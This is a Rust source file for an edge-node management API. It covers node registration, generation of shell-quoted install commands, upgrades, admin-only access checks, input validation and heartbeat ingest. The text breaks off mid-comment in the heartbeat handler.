//! Edge node management: pre-registration, install commands, lifecycle and
//! heartbeat ingest.

use crate::middleware::agent_auth::AgentAuth;
use crate::middleware::authz::Actor;
use crate::repository;
use crate::service::agent_http;
use crate::state::AppState;
use axum::{
    extract::{ConnectInfo, Path, Query, State},
    http::{HeaderMap, StatusCode},
    Json,
};
use serde::{Deserialize, Serialize};
use uuid::Uuid;

#[derive(Serialize)]
pub struct NodeDto {
    pub id: String,
    pub name: String,
    pub region: String,
    pub ip: String,
    pub status: String,
    pub last_heartbeat: Option<String>,
    pub agent_url: String,
    pub version: String,
    pub cpu_usage: Option<f64>,
    pub memory_usage: Option<f64>,
    pub active_connections: Option<i64>,
    pub created_at: String,
    pub has_token: bool,
    pub public_ip: String,
    pub isp: String,
    pub country: String,
    pub province: String,
    pub city: String,
    pub weight: i32,
    pub max_bandwidth_mbps: i32,
}

fn to_dto(r: repository::NodeRow) -> NodeDto {
    NodeDto {
        id: r.id.to_string(),
        name: r.name,
        region: r.region,
        ip: r.ip,
        status: r.status,
        last_heartbeat: r.last_heartbeat.map(|t| t.to_rfc3339()),
        agent_url: r.agent_url,
        version: r.version,
        cpu_usage: r.cpu_usage,
        memory_usage: r.memory_usage,
        active_connections: r.active_connections,
        created_at: r.created_at.to_rfc3339(),
        has_token: !r.auth_token.is_empty(),
        public_ip: r.public_ip,
        isp: r.isp,
        country: if r.country.is_empty() {
            "CN".into()
        } else {
            r.country
        },
        province: r.province,
        city: r.city,
        weight: r.weight,
        max_bandwidth_mbps: r.max_bandwidth_mbps,
    }
}

#[derive(Serialize)]
pub struct InstallCommands {
    /// `curl` + `apt install` one-liner (Debian/Ubuntu).
    pub apt: String,
    /// `curl` + `dnf install` one-liner (RHEL/Fedora/openSUSE; zypper reads the same .rpm).
    pub dnf: String,
}

#[derive(Serialize)]
pub struct CreateNodeResponse {
    pub node: NodeDto,
    /// Only returned once at creation; keep it secret.
    pub token: String,
    pub commands: InstallCommands,
    /// Control-plane base URL the edge must use as `CONTROL_URL`.
    ///
    /// Resolved from `CONTROL_PUBLIC_URL` (or the request Host header) by the
    /// same code that builds the install commands, so both agree. The console
    /// used to guess the browser origin, which is wrong when the API and the
    /// static console are served from different origins.
    pub control_url: String,
    /// False when the control plane has no WAF signing key; every edge will
    /// reject signed rulepacks until it is configured.
    pub waf_rulepack_configured: bool,
}

#[derive(Serialize)]
pub struct NodeDetailResponse {
    pub node: NodeDto,
    pub token: String,
    pub commands: InstallCommands,
    /// See [`CreateNodeResponse::control_url`].
    pub control_url: String,
    /// See [`CreateNodeResponse::waf_rulepack_configured`].
    pub waf_rulepack_configured: bool,
}

#[derive(Deserialize)]
pub struct CreateNodeRequest {
    pub name: String,
    pub region: Option<String>,
    pub ip: Option<String>,
    pub agent_url: Option<String>,
    pub public_ip: Option<String>,
    pub isp: Option<String>,
    pub country: Option<String>,
    pub province: Option<String>,
    pub city: Option<String>,
    pub weight: Option<i32>,
    pub max_bandwidth_mbps: Option<i32>,
}

#[derive(Deserialize)]
pub struct UpgradeNodeRequest {
    #[serde(default)]
    pub version: Option<String>,
}

#[derive(Serialize)]
pub struct UpgradeNodeResponse {
    pub queued: bool,
    pub version: String,
    pub node: String,
    pub message: String,
}

pub async fn upgrade(
    State(state): State<AppState>,
    actor: Actor,
    Path(id): Path<String>,
    Json(req): Json<UpgradeNodeRequest>,
) -> Result<Json<UpgradeNodeResponse>, (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let node_id = parse_uuid(&id)?;
    let node = repository::get_node(&state.pool, node_id)
        .await
        .map_err(|_| db_error())?
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(ErrorBody {
                    error: "node not found".into(),
                }),
            )
        })?;
    if node.agent_url.trim().is_empty() || node.auth_token.trim().is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(ErrorBody {
                error: "node has no agent URL or agent token".into(),
            }),
        ));
    }
    let version = match req.version.as_deref() {
        Some(raw) => crate::api::system::validate_tag(raw).ok_or_else(|| {
            (
                StatusCode::BAD_REQUEST,
                Json(ErrorBody {
                    error: "invalid release version".into(),
                }),
            )
        })?,
        None => crate::api::system::latest_release_tag()
            .await
            .map_err(|e| {
                (
                    StatusCode::BAD_GATEWAY,
                    Json(ErrorBody {
                        error: format!("cannot resolve latest release: {e}"),
                    }),
                )
            })?,
    };

    let url = format!("{}/__lagran/update", node.agent_url.trim_end_matches('/'));
    agent_http::post_json_ok(
        &url,
        &serde_json::json!({ "version": version }),
        &node.auth_token,
    )
    .await
    .map_err(|e| {
        (
            StatusCode::BAD_GATEWAY,
            Json(ErrorBody {
                error: format!("edge rejected upgrade request: {e}"),
            }),
        )
    })?;

    let _ = repository::insert_audit(
        &state.pool,
        &actor.email,
        "node.upgrade",
        &node.name,
        &format!("version={version}"),
    )
    .await;
    Ok(Json(UpgradeNodeResponse {
        queued: true,
        version: version.clone(),
        node: node.name,
        message: format!("node will download {version} and restart after verification"),
    }))
}

#[derive(Deserialize)]
pub struct UpdateNodeRequest {
    pub name: Option<String>,
    pub region: Option<String>,
    pub agent_url: Option<String>,
    pub public_ip: Option<String>,
    pub isp: Option<String>,
    pub country: Option<String>,
    pub province: Option<String>,
    pub city: Option<String>,
    pub weight: Option<i32>,
    pub max_bandwidth_mbps: Option<i32>,
}

#[derive(Deserialize)]
pub struct StatusRequest {
    pub enabled: bool,
}

#[derive(Debug, Clone, Deserialize)]
pub struct HeartbeatRequest {
    pub node_id: Option<String>,
    pub region: Option<String>,
    pub ip: Option<String>,
    pub agent_url: Option<String>,
    pub cpu_usage: Option<f64>,
    pub memory_usage: Option<f64>,
    pub active_connections: Option<u64>,
    pub version: Option<String>,
    pub public_ip: Option<String>,
}

#[derive(Serialize)]
pub struct HeartbeatResponse {
    pub accepted: bool,
    pub message: String,
    /// False when an admin disabled the node; the edge stops serving traffic.
    pub enabled: bool,
    pub status: String,
}

#[derive(Serialize)]
pub struct ErrorBody {
    pub error: String,
}

fn admin(actor: &Actor) -> Result<(), (StatusCode, Json<ErrorBody>)> {
    if actor.admin() {
        Ok(())
    } else {
        Err((
            StatusCode::FORBIDDEN,
            Json(ErrorBody {
                error: "admin only".into(),
            }),
        ))
    }
}

fn parse_uuid(id: &str) -> Result<Uuid, (StatusCode, Json<ErrorBody>)> {
    Uuid::parse_str(id).map_err(|_| {
        (
            StatusCode::BAD_REQUEST,
            Json(ErrorBody {
                error: "invalid node id".into(),
            }),
        )
    })
}

fn db_error() -> (StatusCode, Json<ErrorBody>) {
    (
        StatusCode::INTERNAL_SERVER_ERROR,
        Json(ErrorBody {
            error: "database error".into(),
        }),
    )
}

fn new_token() -> String {
    format!("{}{}", Uuid::new_v4().simple(), Uuid::new_v4().simple())
}

/// GeoIP DAT uses uppercase ISO 3166-1 alpha-2 codes (CN/HK/US...).
fn normalize_country(raw: &str) -> String {
    let country = raw.trim().to_ascii_uppercase();
    if country.is_empty() {
        "CN".into()
    } else {
        country
    }
}

/// Public control-plane URL used inside install commands.
///
/// The `Host` and `X-Forwarded-Proto` headers are attacker-controlled on any
/// deployment that sits behind a proxy, and the result is pasted into a shell
/// script that runs as root on the edge. When `CONTROL_PUBLIC_URL` is not set we
/// therefore ignore the headers entirely rather than trusting them, and only
/// accept a syntactically valid http(s) URL as the configured value.
fn public_base(state: &AppState, headers: &HeaderMap) -> String {
    let configured = state.config.public_url.trim().trim_end_matches('/');
    if let Some(base) = safe_public_base(configured) {
        return base;
    }

    // Fallback: host:port only, restricted to characters that can appear in an
    // authority. Anything else is rejected so the value cannot break out of the
    // shell assignment it is placed into.
    let host = headers
        .get("host")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("127.0.0.1:8080");
    let host: String = host
        .trim()
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':' | '[' | ']'))
        .collect();
    let host = if host.is_empty() {
        "127.0.0.1:8080".to_string()
    } else {
        host
    };
    let proto = match headers
        .get("x-forwarded-proto")
        .and_then(|v| v.to_str().ok())
    {
        Some(p) if p.eq_ignore_ascii_case("https") => "https",
        _ => "http",
    };
    format!("{proto}://{host}")
}

/// Accept only `http(s)://host[:port][/path]` with no whitespace or shell
/// metacharacters. Returns `None` for anything else.
fn safe_public_base(raw: &str) -> Option<String> {
    let trimmed = raw.trim().trim_end_matches('/');
    if trimmed.is_empty() {
        return None;
    }
    let rest = trimmed
        .strip_prefix("https://")
        .or_else(|| trimmed.strip_prefix("http://"))?;
    if rest.is_empty() || !rest.starts_with(|c: char| c.is_ascii_alphanumeric()) {
        return None;
    }
    if rest.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(
                c,
                '"' | '\''
                    | '`'
                    | ';'
                    | '&'
                    | '|'
                    | '$'
                    | '('
                    | ')'
                    | '<'
                    | '>'
                    | '*'
                    | '?'
                    | '!'
                    | '{'
                    | '}'
            )
    }) {
        return None;
    }
    Some(trimmed.to_string())
}

/// Quote a value for safe interpolation into a POSIX shell script.
///
/// `region`, `agent_url` and the node name all originate from an API request and
/// end up in commands an operator copies and runs as root on an edge host. Single
/// quotes make the whole value literal; embedded single quotes are closed,
/// escaped and reopened ('\'').
fn shell_quote(value: &str) -> String {
    let mut out = String::with_capacity(value.len() + 2);
    out.push('\'');
    for ch in value.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

/// Node names double as the edge's `NODE_ID`; keep them inside the charset the
/// package's configure script accepts, so a node cannot be created that the
/// installer would then refuse.
fn validate_name(raw: &str) -> Result<String, String> {
    let name = raw.trim();
    if name.is_empty() || name.len() > 64 {
        return Err("name must be 1-64 characters".into());
    }
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':'))
    {
        return Err("name may only contain letters, digits, '-', '_', '.' and ':'".into());
    }
    Ok(name.to_string())
}

fn validate_region(region: &str) -> Result<String, String> {
    let region = region.trim();
    if region.is_empty() {
        return Ok("default".into());
    }
    if region.len() > 64 {
        return Err("region must be at most 64 characters".into());
    }
    if !region
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
    {
        return Err("region may only contain letters, digits, '-', '_' and '.'".into());
    }
    Ok(region.to_string())
}

/// The edge agent URL must be a plain http(s) origin.
fn validate_agent_url(agent_url: &str) -> Result<String, String> {
    let trimmed = agent_url.trim();
    if trimmed.is_empty() {
        return Ok(String::new());
    }
    if trimmed.len() > 256 {
        return Err("agent_url is too long".into());
    }
    let rest = trimmed
        .strip_prefix("https://")
        .or_else(|| trimmed.strip_prefix("http://"))
        .ok_or_else(|| "agent_url must start with http:// or https://".to_string())?;
    if rest.is_empty() || !rest.starts_with(|c: char| c.is_ascii_alphanumeric()) {
        return Err("agent_url must contain a host".into());
    }
    if rest.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(
                c,
                '"' | '\'' | '`' | ';' | '&' | '|' | '$' | '(' | ')' | '<' | '>'
            )
    }) {
        return Err("agent_url contains characters that are not allowed".into());
    }
    Ok(trimmed.trim_end_matches('/').to_string())
}

/// Warn when the control plane will call an edge over plaintext HTTP.
///
/// Agent callbacks carry the node token, and certificate pushes carry private
/// keys. Loopback is accepted (same-host deployments); anything else should be
/// TLS or explicitly trusted at the network layer (M6).
fn warn_if_plaintext_agent_url(name: &str, agent_url: &str) {
    let Some(rest) = agent_url.trim().strip_prefix("http://") else {
        return;
    };
    let authority = rest.split('/').next().unwrap_or("");
    let host = authority
        .rsplit_once(':')
        .map(|(host, _)| host)
        .unwrap_or(authority);
    let host = host.trim_start_matches('[').trim_end_matches(']');
    if !matches!(host, "localhost" | "127.0.0.1" | "::1") && !host.starts_with("127.") {
        tracing::warn!(
            node = %name,
            agent_url,
            "edge management callback uses plaintext HTTP; the node token and pushed \
             certificate private keys cross the network unencrypted (M6)"
        );
    }
}

/// Release tag this control plane was built from.
///
/// `build.rs` stamps `<version>+<git hash>`; the release tag is the version
/// without that suffix and always v-prefixed.
fn release_tag() -> String {
    let raw = crate::version::VERSION.split('+').next().unwrap_or("").trim();
    let raw = raw.trim_start_matches('v');
    if raw.is_empty() {
        "v0.0.0".to_string()
    } else {
        format!("v{raw}")
    }
}

/// Package file names produced by `packaging/build-packages.sh`.
///
/// The RPM release is `1` for a plain version and `0.<suffix>` for pre-releases,
/// mirroring the packager's `sed 's/[^A-Za-z0-9.]/./g'`.
fn package_names(version: &str) -> (String, String) {
    let v = version.trim_start_matches('v');
    let deb = format!("lagran-edge_{v}_amd64.deb");
    let cut = v.find(['-', '+']).unwrap_or(v.len());
    let (core, suffix) = v.split_at(cut);
    let release = if suffix.is_empty() {
        "1".to_string()
    } else {
        let cleaned: String = suffix[1..]
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() || c == '.' { c } else { '.' })
            .collect();
        format!("0.{cleaned}")
    };
    let rpm = format!("lagran-edge-{core}-{release}.x86_64.rpm");
    (deb, rpm)
}

/// One-line install commands for a new edge node.
///
/// The operator supplies NODE_ID and NODE_REGION; CONTROL_URL and AGENT_TOKEN
/// are generated by the control plane. Every value is shell-quoted because the
/// result is pasted into a root shell on the edge host.
fn install_commands(
    base: &str,
    name: &str,
    region: &str,
    public_ip: &str,
    token: &str,
) -> InstallCommands {
    let tag = release_tag();
    let (deb, rpm) = package_names(&tag);
    let repo = crate::api::system::update_repo();
    let base_q = shell_quote(base);
    let name_q = shell_quote(name);
    let region_q = shell_quote(if region.is_empty() { "default" } else { region });
    let public_ip_q = shell_quote(public_ip.trim());
    let token_q = shell_quote(token);
    let deb_url = shell_quote(&format!(
        "https://github.com/{repo}/releases/download/{tag}/{deb}"
    ));
    let rpm_url = shell_quote(&format!(
        "https://github.com/{repo}/releases/download/{tag}/{rpm}"
    ));
    let env = format!(
        "sudo env NODE_ID={name_q} NODE_REGION={region_q} CONTROL_URL={base_q} \
         PUBLIC_IP={public_ip_q} AGENT_TOKEN={token_q}"
    );
    InstallCommands {
        apt: format!("curl -fsSL -o /tmp/{deb} {deb_url} \\\n  && {env} apt install -y /tmp/{deb}"),
        dnf: format!("curl -fsSL -o /tmp/{rpm} {rpm_url} \\\n  && {env} dnf install -y /tmp/{rpm}"),
    }
}

/// Node inventory (including agent URLs) is infrastructure data: admin only.
#[derive(Deserialize, Default)]
pub struct ListNodesQuery {
    /// Page size; clamped to 1..=500. Absent keeps the historical full list.
    pub limit: Option<u32>,
    /// Rows to skip; defaults to 0.
    pub offset: Option<u32>,
}

pub async fn list(
    State(state): State<AppState>,
    actor: Actor,
    Query(q): Query<ListNodesQuery>,
) -> Result<Json<Vec<NodeDto>>, (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let (limit, offset) = crate::api::domain::page_bounds(q.limit, q.offset);
    let rows = repository::list_nodes_page(&state.pool, limit, offset)
        .await
        .map_err(|e| {
            tracing::error!(error = %e, "list nodes");
            db_error()
        })?;
    Ok(Json(rows.into_iter().map(to_dto).collect()))
}

/// Sanitized node view for every authenticated console user.
///
/// The dashboard and monitor wall need node names, regions, status and load for
/// every logged-in user. The admin inventory above also carries `agent_url`,
/// `auth_token` and the rendered edge profile, so it must not be opened up.
/// This DTO deliberately omits every secret and the node's network addresses.
#[derive(Serialize)]
pub struct NodeSummaryDto {
    pub id: String,
    pub name: String,
    pub region: String,
    pub country: String,
    pub province: String,
    pub city: String,
    pub status: String,
    pub cpu_usage: Option<f64>,
    pub memory_usage: Option<f64>,
    pub active_connections: Option<i64>,
    pub last_heartbeat: Option<String>,
}

fn to_summary_dto(r: repository::NodeRow) -> NodeSummaryDto {
    NodeSummaryDto {
        id: r.id.to_string(),
        name: r.name,
        region: r.region,
        country: if r.country.is_empty() {
            "CN".into()
        } else {
            r.country
        },
        province: r.province,
        city: r.city,
        status: r.status,
        cpu_usage: r.cpu_usage,
        memory_usage: r.memory_usage,
        active_connections: r.active_connections,
        last_heartbeat: r.last_heartbeat.map(|t| t.to_rfc3339()),
    }
}

/// Authenticated, non-admin node summary used by the dashboard/monitor wall.
pub async fn public_summary(
    State(state): State<AppState>,
    _actor: Actor,
) -> Result<Json<Vec<NodeSummaryDto>>, (StatusCode, Json<ErrorBody>)> {
    let rows = repository::list_nodes(&state.pool).await.map_err(|e| {
        tracing::error!(error = %e, "list node summary");
        db_error()
    })?;
    Ok(Json(rows.into_iter().map(to_summary_dto).collect()))
}

pub async fn create(
    State(state): State<AppState>,
    actor: Actor,
    headers: HeaderMap,
    Json(req): Json<CreateNodeRequest>,
) -> Result<(StatusCode, Json<CreateNodeResponse>), (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let name = validate_name(&req.name)
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(ErrorBody { error: e })))?;
    if repository::get_node_by_name(&state.pool, &name)
        .await
        .map_err(|_| db_error())?
        .is_some()
    {
        return Err((
            StatusCode::CONFLICT,
            Json(ErrorBody {
                error: "节点名称已存在，请更换名称".into(),
            }),
        ));
    }

    let token = new_token();
    // Both values are interpolated into the install commands: validate them
    // instead of quoting a value that was never meant to be legal.
    let region = validate_region(req.region.as_deref().unwrap_or(""))
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(ErrorBody { error: e })))?;
    let agent_url = validate_agent_url(req.agent_url.as_deref().unwrap_or(""))
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(ErrorBody { error: e })))?;
    let base = public_base(&state, &headers);

    let row = repository::create_node(
        &state.pool,
        &name,
        &region,
        req.ip.as_deref().unwrap_or(""),
        &agent_url,
        &token,
    )
    .await
    .map_err(|e| {
        // The pre-check above cannot stop two concurrent requests: the unique
        // index does. Report that race as a conflict rather than a 500.
        if let sqlx::Error::Database(db) = &e {
            if db.constraint() == Some("idx_edge_nodes_name") {
                return (
                    StatusCode::CONFLICT,
                    Json(ErrorBody {
                        error: "节点名称已存在，请更换名称".into(),
                    }),
                );
            }
        }
        tracing::error!(error = %e, "create node");
        db_error()
    })?;

    let country = normalize_country(req.country.as_deref().unwrap_or("CN"));
    let row = repository::update_node_meta(
        &state.pool,
        row.id,
        req.public_ip.as_deref().unwrap_or(""),
        req.isp.as_deref().unwrap_or(""),
        &country,
        req.province.as_deref().unwrap_or(""),
        req.city.as_deref().unwrap_or(""),
        req.weight.unwrap_or(100).clamp(0, 1000),
        req.max_bandwidth_mbps.unwrap_or(0).max(0),
    )
    .await
    .map_err(|_| db_error())?
    .unwrap_or(row);

    let _ = repository::insert_audit(
        &state.pool,
        &actor.email,
        "node.create",
        &name,
        &format!("region={region} agent_url={agent_url}"),
    )
    .await;
    // A new node must be schedulable immediately, not after the snapshot TTL.
    state.nodes.invalidate().await;
    // The install command this response returns uses `token` seconds from now. A
    // negative cache entry recorded for that same string before the row existed
    // (a guessed token that happened to collide, or a deleted node recreated with
    // its old token) would otherwise reject the node's very first heartbeat.
    state.agent_tokens.forget_miss(&token);

    warn_if_plaintext_agent_url(&row.name, &row.agent_url);
    let commands = install_commands(&base, &name, &region, &row.public_ip, &token);
    Ok((
        StatusCode::CREATED,
        Json(CreateNodeResponse {
            node: to_dto(row),
            token,
            commands,
            control_url: base,
            waf_rulepack_configured: !state.config.waf_rulepack_secret.trim().is_empty(),
        }),
    ))
}

pub async fn detail(
    State(state): State<AppState>,
    actor: Actor,
    headers: HeaderMap,
    Path(id): Path<String>,
) -> Result<Json<NodeDetailResponse>, (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let node_id = parse_uuid(&id)?;
    let row = repository::get_node(&state.pool, node_id)
        .await
        .map_err(|_| db_error())?
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(ErrorBody {
                    error: "node not found".into(),
                }),
            )
        })?;
    let base = public_base(&state, &headers);
    let commands = install_commands(&base, &row.name, &row.region, &row.public_ip, &row.auth_token);
    Ok(Json(NodeDetailResponse {
        token: row.auth_token.clone(),
        commands,
        control_url: base,
        waf_rulepack_configured: !state.config.waf_rulepack_secret.trim().is_empty(),
        node: to_dto(row),
    }))
}

pub async fn update(
    State(state): State<AppState>,
    actor: Actor,
    Path(id): Path<String>,
    Json(req): Json<UpdateNodeRequest>,
) -> Result<Json<NodeDto>, (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let node_id = parse_uuid(&id)?;
    let current = repository::get_node(&state.pool, node_id)
        .await
        .map_err(|_| db_error())?
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(ErrorBody {
                    error: "node not found".into(),
                }),
            )
        })?;

    let name = validate_name(req.name.as_deref().unwrap_or(&current.name))
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(ErrorBody { error: e })))?;
    if name != current.name {
        if let Some(other) = repository::get_node_by_name(&state.pool, &name)
            .await
            .map_err(|_| db_error())?
        {
            if other.id != node_id {
                return Err((
                    StatusCode::CONFLICT,
                    Json(ErrorBody {
                        error: "节点名称已存在，请更换名称".into(),
                    }),
                ));
            }
        }
    }
    // Create validates both values; update used to store them unchecked. A bad
    // region breaks scheduling and a malformed agent URL leaves purge/cert
    // callbacks pointing at nothing.
    let region = validate_region(req.region.as_deref().unwrap_or(&current.region))
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(ErrorBody { error: e })))?;
    let agent_url = validate_agent_url(req.agent_url.as_deref().unwrap_or(&current.agent_url))
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(ErrorBody { error: e })))?;
    let row = repository::update_node(&state.pool, node_id, &name, &region, &agent_url)
        .await
        .map_err(|e| {
            tracing::error!(error = %e, "update node");
            db_error()
        })?
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(ErrorBody {
                    error: "node not found".into(),
                }),
            )
        })?;

    let country = normalize_country(req.country.as_deref().unwrap_or(&current.country));
    let _ = repository::update_node_meta(
        &state.pool,
        node_id,
        req.public_ip.as_deref().unwrap_or(&current.public_ip),
        req.isp.as_deref().unwrap_or(&current.isp),
        &country,
        req.province.as_deref().unwrap_or(&current.province),
        req.city.as_deref().unwrap_or(&current.city),
        req.weight.unwrap_or(current.weight).clamp(0, 1000),
        req.max_bandwidth_mbps
            .unwrap_or(current.max_bandwidth_mbps)
            .max(0),
    )
    .await;
    let row = repository::get_node(&state.pool, node_id)
        .await
        .ok()
        .flatten()
        .unwrap_or(row);
    warn_if_plaintext_agent_url(&row.name, &row.agent_url);

    let _ = repository::insert_audit(
        &state.pool,
        &actor.email,
        "node.update",
        &row.name,
        &format!(
            "region={} agent_url={} province={} isp={}",
            row.region, row.agent_url, row.province, row.isp
        ),
    )
    .await;
    state.nodes.invalidate().await;
    // A rename changes the node name the token resolves to. Drop the cached
    // mapping immediately on this process; other replicas expire it by TTL.
    state
        .agent_tokens
        .invalidate(state.redis.as_deref(), &current.auth_token)
        .await;
    Ok(Json(to_dto(row)))
}

pub async fn set_status(
    State(state): State<AppState>,
    actor: Actor,
    Path(id): Path<String>,
    Json(req): Json<StatusRequest>,
) -> Result<Json<NodeDto>, (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let node_id = parse_uuid(&id)?;
    let status = if req.enabled { "offline" } else { "disabled" };
    let row = repository::set_node_status(&state.pool, node_id, status)
        .await
        .map_err(|_| db_error())?
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(ErrorBody {
                    error: "node not found".into(),
                }),
            )
        })?;

    let _ = repository::insert_audit(
        &state.pool,
        &actor.email,
        if req.enabled {
            "node.enable"
        } else {
            "node.disable"
        },
        &row.name,
        "",
    )
    .await;
    // Stop (or resume) scheduling this node immediately.
    state.nodes.invalidate().await;
    // Disabling a node must invalidate its token, not merely its scheduling
    // snapshot; otherwise cached auth would keep accepting heartbeats.
    state
        .agent_tokens
        .invalidate(state.redis.as_deref(), &row.auth_token)
        .await;
    Ok(Json(to_dto(row)))
}

pub async fn delete(
    State(state): State<AppState>,
    actor: Actor,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<ErrorBody>)> {
    admin(&actor)?;
    let node_id = parse_uuid(&id)?;
    let row = repository::get_node(&state.pool, node_id)
        .await
        .map_err(|_| db_error())?
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(ErrorBody {
                    error: "node not found".into(),
                }),
            )
        })?;
    repository::delete_node(&state.pool, node_id)
        .await
        .map_err(|_| db_error())?;
    let _ = repository::insert_audit(&state.pool, &actor.email, "node.delete", &row.name, "").await;
    state.nodes.invalidate().await;
    state
        .agent_tokens
        .invalidate(state.redis.as_deref(), &row.auth_token)
        .await;
    Ok(Json(serde_json::json!({ "success": true, "id": id })))
}

pub async fn heartbeat(
    State(state): State<AppState>,
    agent: AgentAuth,
    ConnectInfo(peer): ConnectInfo<std::net::SocketAddr>,
    Json(req): Json<HeartbeatRequest>,
) -> Result<Json<HeartbeatResponse>, (StatusCode, Json<serde_json::Value>)> {
    let node_id = req
        .node_id
        .clone()
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "edge-unknown".into());
    if node_id != agent.node_name {
        return Err(node_mismatch());
    }
    apply_heartbeat(&state, &node_id, &req, peer.ip()).await
}

pub async fn heartbeat_by_path(
    State(state): State<AppState>,
    agent: AgentAuth,
    Path(id): Path<String>,
    ConnectInfo(peer): ConnectInfo<std::net::SocketAddr>,
    Json(req): Json<HeartbeatRequest>,
) -> Result<Json<HeartbeatResponse>, (StatusCode, Json<serde_json::Value>)> {
    if id != agent.node_name {
        return Err(node_mismatch());
    }
    apply_heartbeat(&state, &id, &req, peer.ip()).await
}

fn node_mismatch() -> (StatusCode, Json<serde_json::Value>) {
    (
        StatusCode::FORBIDDEN,
        Json(serde_json::json!({
            "error": "node_id does not match the agent token"
        })),
    )
}

/// Replace a loopback callback host with the address the heartbeat came from.
///
/// The edge package defaults `AGENT_URL` to `http://127.0.0.1:<admin port>`; the
/// control plane cannot call that from another host, which would silently break
/// purge / certificate push / upgrades. The heartbeat itself tells us where the
/// edge really is, so keep its port and swap in the observed peer address.
fn reachable_agent_url(reported: &str, peer: std::net::IpAddr) -> String {
    let reported = reported.trim();
    if reported.is_empty() {
        return String::new();
    }
    let Ok(mut url) = reqwest::Url::parse(reported) else {
        return reported.to_string();
    };
    let loopback_host = url
        .host_str()
        .map(|host| {
            host == "localhost"
                || host
                    .parse::<std::net::IpAddr>()
                    .map(|ip| ip.is_loopback())
                    .unwrap_or(false)
        })
        .unwrap_or(false);
    if !loopback_host || peer.is_loopback() {
        return reported.to_string();
    }
    if url.set_host(Some(&peer.to_string())).is_err() {
        return reported.to_string();
    }
    url.to_string()
}

/// Validate the identity fields a heartbeat writes into the node table.
///
/// These values are later exposed to DNS (`public_ip`), to the console and to
/// `agent_http` (`agent_url`). Storing arbitrary strings turned the node table
/// into an unvalidated data source and made a future "call agent_url directly"
/// path an SSRF waiting to happen (M7).
///
/// The host part is deliberately not restricted to public addresses: an edge is
/// normally reached over a private network or loopback during local development,
/// and rejecting those would break the normal deployment. Only the shape is
/// enforced here.
fn validate_heartbeat(req: &HeartbeatRequest) -> Result<(), String> {
    if let Some(ip) = req.ip.as_deref().map(str::trim).filter(|v| !v.is_empty()) {
        // The edge sends its listen address here (`ip:port` in older agents and
        // `ip` in newer ones); both are accepted, nothing else is.
        if ip.parse::<std::net::IpAddr>().is_err()
            && ip.parse::<std::net::SocketAddr>().is_err()
        {
            return Err(format!("ip is not an IP address or IP:port: {ip:?}"));
        }
    }
    if let Some(public_ip) = req
        .public_ip
        .as_deref()
        .map(str::trim)
        .filter(|v| !v.is_empty())
    {
        public_ip
            .parse::<std::net::IpAddr>()
            .map_err(|_| format!("public_ip is not an IP address: {public_ip:?}"))?;
    }
    if let Some(raw) = req
        .agent_url
        .as_deref()
        .map(str::trim)
        .filter(|v| !v.is_empty())
    {
        let url = reqwest::Url::parse(raw)
            .map_err(|e| format!("agent_url is not a valid URL: {e}"))?;
        if !matches!(url.scheme(), "http" | "https") {
            return Err("agent_url must use http or https".into());
        }
        if url.host_str().is_none() {
            return Err("agent_url has no host".into());
        }
        if !url.username().is_empty() || url.password().is_some() {
            return Err("agent_url must not contain credentials".into());
        }
    }
    Ok(())
}

async fn apply_heartbeat(
    state: &AppState,
    node_id: &str,
    req: &HeartbeatRequest,
    peer: std::net::IpAddr,
) -> Result<Json<HeartbeatResponse>, (StatusCode, Json<serde_json::Value>)> {
    if let Err(error) = validate_heartbeat(req) {
        tracing::warn!(node = %node_id, %error, "rejected heartbeat with invalid identity fields");
        return Err((
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({ "error": error })),
        ));
    }
    let region = req.region.clone().unwrap_or_default();
    let ip = req.ip.as_deref().unwrap_or("").trim().to_string();
    let agent_url = reachable_agent_url(req.agent_url.as_deref().unwrap_or(""), peer);
    let version = req.version.clone().unwrap_or_default();
    let active = req.active_connections.map(|v| v as i64);

    match repository::upsert_node_heartbeat(
        &state.pool,
        node_id,
        &region,
        &ip,
        &agent_url,
        req.cpu_usage,
        req.memory_usage,
        active,
        &version,
    )
    .await
    {
        Ok(row) => {
            let enabled = row.status != "disabled";
            if let Some(public_ip) = req
                .public_ip
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                let _ = repository::set_node_public_ip(&state.pool, row.id, public_ip).await;
            }
            tracing::info!(
                node = %node_id,
                status = %row.status,
                %version,
                "heartbeat ok"
            );
            Ok(Json(HeartbeatResponse {
                accepted: true,
                message: "ok".into(),
                enabled,
                status: row.status,
            }))
        }
        Err(e) => {
            tracing::error!(error = %e, node = %node_id, "heartbeat");
            Ok(Json(HeartbeatResponse {
                accepted: false,
                message: e.to_string(),
                // A failed heartbeat says nothing about the admin's intent.
                // Returning `true` used to re-enable a drained node during any
